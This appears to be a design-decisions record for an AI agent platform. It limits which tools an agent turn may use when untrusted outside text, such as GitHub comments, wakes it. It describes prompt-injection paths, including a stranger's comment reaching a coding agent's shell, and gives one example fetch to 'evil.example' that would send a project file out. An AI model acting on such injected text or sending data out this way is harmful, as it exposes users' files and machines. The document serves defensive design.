# FIX-2686 · Decisions

[Spec](SPEC.md) · **Decisions**

## The tree

```mermaid
flowchart TD
  I["FIX-2686"] --> D1["D1 · a short list stays on"]
  D1 -.->|"a new tool starts on"| X1["name the dangerous ones"]
  I --> D2["D2 · a coding task waits for your yes"]
  D2 -.->|"a comment reaches a shell"| X2["start it, as other tasks do"]
  I --> D3["D3 · your reply opens the rest"]
  D3 -.->|"a stranger fills your Inbox"| X3["approve each call"]
  I --> D4["D4 · someone you trust isn't limited"]
  D4 -.->|"your list counts for nothing"| X4["limit every delivery"]
```

*Outside text* below means text from anyone not on your trusted reviewers list. Solid edges are what you're signing. Dashed edges lost, and the label says why.

<a name="d1"></a>
## D1 · A short list stays on, and everything else is off

| | |
|---|---|
| **Instead of** | Naming the dangerous tools and leaving the rest on |
| **Because** | Plugins add tools all the time, and nobody updates a list of dangerous ones for each. Here a tool nobody thought about is off |
| **Locks in** | `{ except: [names] }` on `disabledTools`. The list is Workforce's, and no app setting widens it. Web `search` and `fetch` are off |

![Which tools a turn woken by outside text has: a short list that stays on, chosen, beside a list of dangerous ones. Decides it: a tool a plugin adds later. Price: no web lookups on that turn](figures/d1-short-list.svg)

It comes down to a tool added later: a list of dangerous ones leaves it on for strangers.

Web lookups are the real cost. `fetch` writes nothing, but an address like `evil.example/?q=<your file>` sends your
file out. A turn that can read your project can't also be allowed to call any address.

| Stays on | Why it can stay |
|---|---|
| `globProjectSource`, `readProjectSource`, `grepProjectSource`, `globSource`, `readSource`, `grepSource`, `discover`, `listProjects`, `listRoutines`, `listDelegates`, `listTasks`, `getTask`, `loadSkill` | Reads what the app holds, or the project's own repository. The answer goes to this turn only |
| `createTask`, `tell` | Goes to your own team, and carries the mark. A coding task waits ([D2](#d2)) |
| `askUser`, `reportProgress` | Shown to you, in the app |
| **Everything else is off** | Today: web `search`, `fetch` and `crawl`; `bash`; `updateTask`; `askSession` and `consultSessionHistory`; saving, pausing or deleting a routine; hire and fire; changing a project or its repository; changing delegates; standing rules; `publishEvent`; memory's tools; every MCP and plugin tool |

**What would change my mind:** workers that follow pull requests mostly need the web. Then a fetch limited to sites
you list is worth building.

<a name="d2"></a>
## D2 · A coding task from such a turn waits for your yes

| | |
|---|---|
| **Instead of** | Starting it, as a task for any other teammate starts |
| **Because** | The limit can't reach a coding agent's files and shell (ER-6). A teammate's task starts at once because it carries the short list. A coding task would turn a stranger's words into commands on your machine |
| **Locks in** | The board's existing hold, shown in Inbox with the goal. The same goes for a worker whose flow doesn't use Workforce's own tools, and so has no limit. A message to a running coding task from such a turn is refused. `inferredWork: auto` doesn't skip it |

![What happens to a coding task filed from outside text: wait for your yes, chosen, beside start at once. Decides it: what the coding agent can do. Price: one more press for a fix you wanted](figures/d2-coding-waits.svg)

It comes down to what a coding agent can do: started at once, a comment reaches a shell.

The card does quote a goal a stranger may have shaped. It is one card for one task, and it shows the whole goal.

A trusted reviewer's comment starts a coding task at once ([D4](#d4)), and still gets its fix on a task's own pull request.

**What would change my mind:** [FIX-1930](https://linear.app/fixpoint-labs/issue/FIX-1930), which puts a real wall around a coding run.

<a name="d3"></a>
## D3 · You open the rest by replying

| | |
|---|---|
| **Instead of** | An Approve in Inbox for each call, as the November draft asked |
| **Because** | A fooled turn could put request after request in front of you, each worded by a stranger. A reply is something you wrote, in your words, and it needs nothing new |
| **Locks in** | A tool that is off is refused, never paused. Answering a question on a marked task opens nothing: that task stays limited. The issue's "unless the person confirms" means your own message |

![How you allow more: reply in the conversation, chosen, beside approve each call. Decides it: who words the request. Price: you type instead of pressing](figures/d3-reply.svg)

It comes down to who words the request: an Approve card shows a stranger's input, a reply is yours.

**What would change my mind:** people often reply only to say "yes, do that".

<a name="d4"></a>
## D4 · A turn a trusted reviewer wakes isn't limited

| | |
|---|---|
| **Instead of** | Limiting every turn a service wakes, whoever wrote the text |
| **Because** | The owner's rule, on this pull request on 2026-12-30: a turn woken from a trusted source doesn't ask or block, unless the action is dangerous |
| **Locks in** | *Trusted* is the list you already keep for coding tasks: listed, and able to push to the repository, or a listed bot. *Dangerous* is what already needs you today: hiring, firing, and giving a project a repository. Everyone else gets D1 to D3 |

![What a turn a trusted reviewer wakes can do: everything, with dangerous tools still asking, chosen, beside the short list. Decides it: you already chose who to trust. Price: a stranger's words that a reviewer pasted aren't limited](figures/d4-trusted.svg)

It comes down to who you trust: you decided that once, on your list.

The price is real, and a security review rated it high: a reviewer you trust can paste a stranger's words. FIX-3452's
warning still comes with them, and the dangerous tools still need you.

**What would change my mind:** your reviewers, bots included, often paste strangers' text.

## Decided, not asked

- **A turn is limited when the message that woke it is marked, or the task it works on is.** That covers a message
  landing, a task claimed, steered or answered, and a filed task's ending. The mark is read from the server's own
  record, never from the text or a caller (BP-031).
- **The mark on a task never clears.** A comment's task must not gain tools because you answered its question. A yes on a
  held task starts it, still marked. Outside words written on an open task mark it too. A coding task on its
  own pull request hears only trusted reviewers, so they never mark it.
- **The limit rides on the tools mixin every Workforce flow shares** (`workerTurnTools`), so DevTeam's lead has it as
  well as Workstation's agent. A flow without that mixin gets a marked message as a line, and runs no turn on it. Coding
  flows and the pull request workstream keep their own rule, the trusted reviewers list.
- **A marked turn feeds no memory.** Memory's capture runs after the answer and isn't a tool, so the list can't reach it.
  Every mixin's after-answer step is skipped on such a turn, not only memory's, for D1's reason: nobody has decided about
  a plugin's yet. An app's own `answerCompleted` steps still run.
- **Every service delivery is marked unless a trusted reviewer wrote it,** by webhook or poll. The server decides when it
  arrives, with the check the coding tasks' screen already makes (`githubTrustedReviewersScreen`). If GitHub can't be
  asked, or the service has no such list, it is marked. So is a failed check: its name can be a stranger's, and nobody on
  your list wrote it. Being a member of the project isn't enough: the list is the one place you say who you trust.
- **Trust is about who wrote the words, not who sent the event.** The author and the last editor of the text must both be
  trusted. The poll names only a comment's author today, so for an edited one it must ask GitHub who edited it, and a
  delivery is marked when that can't be known. When a trusted reviewer acts on something a stranger wrote, such as
  labelling their issue, the words are the stranger's, so it is marked.
- **A trusted delivery leaves out the pull request's title,** which a stranger may have written, and names its number. So
  a trusted review on a stranger's pull request is still not limited.
- **Your own GitHub account isn't trusted by itself,** because your workers can post with it. Add it to the list if you want it.
- **Events your own team publishes aren't outside text,** and a marked turn can't publish one.
- **A marked turn reaches no other conversation,** from a poll as from a webhook. The engine's fence (`fenceNamedReach`)
  reads the delivery origin, which only a webhook sets today. A run started from a marked message or task sets it too, as
  [FIX-2942 D1](../FIX-2942/DECISIONS.md) left to this issue.
- **A follow-up filed on a coding task waits too,** when such a turn files it. Its worker comes from the root task.
- **`updateTask` is off.** Editing a task you filed would put a stranger's words under your name.
- **`tell` stays on,** and carries the mark. `askSession` is off.
- **A session's own `disabledTools` still apply,** on top of the short list.
- **A service's message with no mark counts as marked.** One can be waiting when this ships. Tasks and timers stored before
  it are reset, with no migration.
- **Timers keep the engine's delivery origin,** in all four stores. The owner asked for this on the issue on 2026-12-01.

## Considered and dropped

| Alternative | Why it lost |
|---|---|
| A mark each tool's author sets (`reads: true`) | Every tool in every package and plugin would need a decision now. A list covers the same tools in one place |
| Limit only text that FIX-3452's check flags | The check misses some. A limit that a clean score lifts is one the attacker aims at |
| Mark the whole conversation until you say it's safe | Your next turn would lose its tools too |
| Hold every task, not only coding tasks | The short list already goes with a teammate's task, so there is little left to ask about |
| Wait for a trust setting on every request ([FIX-1645](https://linear.app/fixpoint-labs/issue/FIX-1645)) | Not designed yet. This mark can become its first reader |

## Settled

**No POC.** Its two premises already ran: a tool named in `disabledTools` is refused when called, mixins' tools included
([FIX-3370](../FIX-3370/DECISIONS.md#settled)), and a filing can wait on the user from a delivery's turn
(`goals/webhook-routing/inferred-work-waits-in-observe`).

## Analysis

2026-12-30 · watermark 2026-12-30, when the epic was filed · by a separate reader, from the code; nothing was run ·
**Right approach, with changes.**

1. **Reuse** — `reuse-review`: extends existing pieces throughout. *Folded: the closest one is the unasked-for mark, not the hop count.*
2. **Prior art** — the AI SDK's [`activeTools`](https://ai-sdk.dev/docs/reference/ai-sdk-core/generate-text) is also a list
   to keep. Meta's [Rule of Two](https://ai.meta.com/blog/practical-ai-agent-security/) lets an agent have two of
   untrusted text, private data, and acting or sending out. It supports D1.
3. **Other shapes** — *folded: the limit rides on the shared mixin. In one generator it would have missed DevTeam's lead.*
4. **New factors** — only FIX-3452 bears on it, and it is covered.
5. **Necessity** — earns its place, `{ except }` included.
6. **Ergonomics** — `disabledTools: { except }` is a double negative. Acceptable beside a second setting.
7. **Concerns** — three, all *folded*: answering a marked task's question opened every tool, memory kept a stranger's words, and a
   coding task you asked for ends unmarked, which led to [D4](#d4).

A second reader saw only the goal. It added the second host, every route out, and three controls.

## Notes for the implementer

- `takeFinishedTasks` hands a marked task's result to a running turn that has every tool. Same class as *Leaves*.
- `answerOnBoard` also writes message records. It wakes no one, and should carry the mark.
- Refuse a message to a running coding task at `tell`, not at the steer write: trusted reviews use that write.
- Consider one open card per turn, so a comment can't fill your Inbox.
- Read the mark onto request state when the turn starts, as the hop count is, not from the record before every step.

## How it got here

- **November draft:** a new check on every tool call, asking for an Approve on each write.
- **Draft** — framed as "outside text can start reading and reporting, and nothing more". Builds on FIX-3370's tool
  filter and the board's hold, as the epic asks.
- **Analysis** — the limit moved from one generator to the shared mixin, memory joined the goal, and answering a task's question stopped
  opening its tools.
- **Review, round 1** — the fence on other conversations now covers polls and filed tasks, D1 names
  every tool that stays on, an old message with no mark is limited, and the reviewed coding task became D4.

- **The owner's comment** — a trusted reviewer's turn isn't limited. D4 became that rule, for every such turn and not only a
  reviewed coding task. The first draft limited every delivery.
- **Review, round 2** — trust now follows who wrote and last edited the words, and a stranger's title is left out.

**Open: none.**
